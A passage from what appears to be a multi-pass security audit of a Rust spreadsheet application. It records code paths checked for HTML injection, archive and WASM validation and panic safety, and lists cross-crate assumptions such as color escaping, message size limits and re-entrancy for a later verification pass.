- **`apps/dna-grid/src/rows.rs:358-408` (`Plain::cell` + `<template>.set_inner_html`):** Only called at `apps/dna-grid/src/lib.rs:3293`. All attributes (`column`, `selected`, `classes`, `location`, `provenance`, `filter_header`) are grid-generated ASCII tokens, and `text` escapes `&`, `<`, `>`, `\r`, and drops `\0`.
- **`apps/dna-view-notebook/src/markdown.rs:85,103-107`:** `Event::Html` and `Event::InlineHtml` are pushed as `Piece::Text` (rendered as escaped DOM text via Leptos), and link `href`s are strictly allowlisted to `https://`, `http://`, and `mailto:`.
- **`apps/dna-formula-ui/src/clipboard.rs:438-664`:** `markup()` reconstructs only allowlisted table tags (`table|thead|tbody|tfoot|tr|td|th|br`), strips `script`/`style`/`template` bodies, escapes all kept attributes, parses inside an inert `<template>` never attached to the live DOM, and enforces `TEXT_LIMIT` and `COPY_CELL_LIMIT`.
- **`apps/dna-formula-ui/src/style.rs:25-63` (`styled`/`styles_out`) & callers (`objects.rs`, `printing.rs`, `slicers.rs`, `drawn_shape.rs`, `control_face.rs`, `omml.rs`):** Workbook text/descriptions are HTML-escaped, font names are CSS-hex-escaped (`drawn_shape.rs:834-840`), theme colors are validated to 6 hex digits in `calc-doc` (`hostile_zip.rs:415`), and OMML MathML (`omml.rs`) escapes all element text and attribute values.
- **`apps/dna-ext-sdk/src/{lib.rs, worker.rs, bin/dna-live-tree.rs}`:** Enforces stored-only 3-entry ZIP with `take(max + 1)`, Ed25519 `verify_strict`, `wasmparser` checks (no imports, no start fn, 1 unshared 32-bit memory ≤ 32 MiB, bounded tables, no `TableGrow`), `checked_add` memory range checks, `RenderTree::bounded(0, &mut 512)`, and manifest-scoped `Intent` checks.
- **`calc-skin-host` 76 production `.unwrap()`/`.expect()` sites:** Audited across `batch.rs`, `calculation.rs`, `cell_format.rs`, `chart_design.rs`, `contributions.rs`, `dependencies.rs`, `effects.rs`, `issues.rs`, `lib.rs`, `macros.rs`, `office_addins.rs`, `office_connection.rs`, `picture.rs`, `pivot_rule.rs`, `placement.rs`, `proposal.rs`, `publication.rs`, `query.rs`, `rows.rs`, `structure.rs`, `surfaces.rs`, `survey.rs`, `waiting_macro.rs`, `watched.rs`, `wire_session.rs`. Each is guarded by a verified local invariant (e.g., `CellKey::new` within an already-validated `GridArea`, fixed-slice `try_into()`, or exhaustive lookup table).
- **`waiting_macro.rs` vs `office_panes.rs` re-entrancy:** Verified `State::answer_pane` (`office_panes.rs:98-100`) explicitly refuses Office Add-in requests while `self.runtime.macro_waits()` is true, preventing concurrent workbook mutation or overwriting `state.waiting_macro`.

---

## Cross-Crate Assumptions (For Pass 3 Verification)

1. **`calc-doc` Theme Color Hex Validation (`calc-skin-host/src/slicers.rs:41-44`, `dna-grid/src/slicers.rs:51-106`, `calc-skin/src/drawn_shape.rs:1039,1075,1351`):**
   - `slicers::markup` and `drawn_shape::shape_markup` interpolate resolved colors directly into HTML/SVG markup passed to `element.set_inner_html` (`use:styled`). This relies on `calc_doc::look::resolve_color` and `calc_host::shape_colour::css` **never** returning arbitrary unvalidated characters (like `"` or `<`) from untrusted workbook XML. Pass 3 should verify every producer of `SlicerLook`, `DrawnShape` colors, and `ChartView` palette/series colors (`calc-chart-render/src/svg.rs:259,377,489,2551,2920`).
2. **Upstream XML / Wire Depth & Size Limits (`calc-skin-host/src/omml.rs`, `drawn.rs`, `calc-skin/src/wire.rs`):**
   - `calc-skin::wire::decode` (`wire.rs:272-287`) deserializes arbitrary `Envelope` JSON with `serde_json::from_slice` without a message size cap, relying on transports (`dnacalc serve` WebSocket — which Pass 1 noted has `max_message_size(None)`! — and desktop WebView IPC) to bound frame sizes.
   - `omml.rs` and `drawn.rs` assume `calc-xml` / `calc-doc` enforce maximum XML nesting depth so recursive traversal cannot stack-overflow.
3. **Host-Side Single-Threaded Re-entrancy & `RefCell` Borrowing (`calc-skin-host/src/lib.rs`, `waiting_macro.rs`, `surfaces.rs`):**
   - `waiting_macro.rs:602,618,633` (`resume`, `wait_box_ended`, `run_box_ended`) and `office_panes.rs:226,306` call panicking `state.borrow_mut()`. They assume **every** caller of `surfaces::run(settled)` and every surface `input` handler has already dropped all borrows of `SkinHost.state`. Pass 3 should verify all native desktop (`dna-calc-desktop`) and `dnacalc serve` re-entrant event pumps (COM callbacks, Win32 message pumps, `Application.Wait`) never call back into `SkinHost` while `state` is borrowed.
4. **Native Carrier Enforcement of Iframe & Subframe Isolation (`dna-calc-desktop`, `calc-platform-desktop`, `dnacalc serve`):**
   - `office-frame.html` and `dna-kit/src/office_panes.rs` assume the desktop WebView host (`WebView2` / `wry`) blocks untrusted iframe navigations and enforces origin checks on `WebMessageReceived` so an Office Add-in iframe cannot spoof host IPC or exfiltrate workbook data via navigation.
5. **Enum Parity Between `calc-skin-host` and `calc-host` (`pivot_rule.rs:29,48,57,68,78`, `chart_design.rs:118`):**
   - `pivot_rule.rs` and `chart_design.rs` use `.expect("every ... is listed")` over static arrays instead of exhaustive `match`. Adding a new variant to `calc_host::PivotTest`, `calc_host::PivotTop`, `calc_host::PivotRule::Period`, or chart series kinds without updating these arrays will panic at runtime instead of failing at compile time.
6. **`calc-host::HostSession::prepare_entries_from` Copy/Selection Ceiling (`calc-skin-host/src/batch.rs:1257-1299`, `agent/tools.rs:353-357`):**
   - `batch.rs` (`EnterSelection`, `FormatCells`, `ClearContents`) and MCP `propose_changes` assume `calc-host` (`COPY_LIMIT` in `session.rs:3338` and `cell_format::prepare`) bounds cell iteration/allocation for full-sheet selections (`A1:XFD1048576`). Pass 3 should verify `cell_format::prepare` and `ClearContents` enforce equivalent bounds on `calc-host`'s side.
7. **Desktop WebView `DesktopWorker` Extra-Channel Cleanup (`desktop-bridge.js:172-182` <-> `dna-calc-desktop/src/carrier.rs`):**
   - `desktop-bridge.js` assumes `dna-calc-desktop` either caps or garbage-collects extra `WireSession` channels (`@N\u0002`), since `DesktopWorker.terminate()` does not currently send `bye` outside `socketCarrier` mode.
